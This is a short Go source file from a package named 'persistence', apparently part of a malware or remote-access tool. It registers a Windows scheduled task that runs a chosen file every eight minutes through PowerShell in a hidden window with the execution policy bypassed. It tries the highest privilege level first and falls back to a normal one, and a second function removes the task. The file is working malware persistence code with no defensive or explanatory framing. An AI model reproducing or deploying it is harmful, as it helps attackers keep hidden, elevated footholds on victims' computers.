package persistence

import (
	"fmt"

	"github.com/horobimasu/gotils"
)

func AddToScheduler(filePath string) error {
	command := fmt.Sprintf(
		"powershell -nop -w hidden -ep bypass -c \"& '%s'\"",
		filePath,
	)

	err := gotils.RunProgram(
		"schtasks", "/create", "/f",
		"/rl", "HIGHEST",
		"/sc", "minute",
		"/mo", "8",
		"/tn", getPersistenceName(_PERSISTENCE_NAME_SCHEDULER),
		"/tr", command,
	)

	if err != nil {
		// core.LogWarning("[AddToScheduler] failed to add to scheduler with run level HIGHEST - %v", err)

		err = gotils.RunProgram(
			"schtasks", "/create", "/f",
			"/sc", "minute",
			"/mo", "8",
			"/tn", getPersistenceName(_PERSISTENCE_NAME_SCHEDULER),
			"/tr", command,
		)

		if err != nil {
			return err
		}
	}

	return nil
}

func RemoveFromScheduler() error {
	return gotils.RunProgram(
		"schtasks", "/delete",
		"/tn", getPersistenceName(_PERSISTENCE_NAME_SCHEDULER),
		"/f",
	)
}
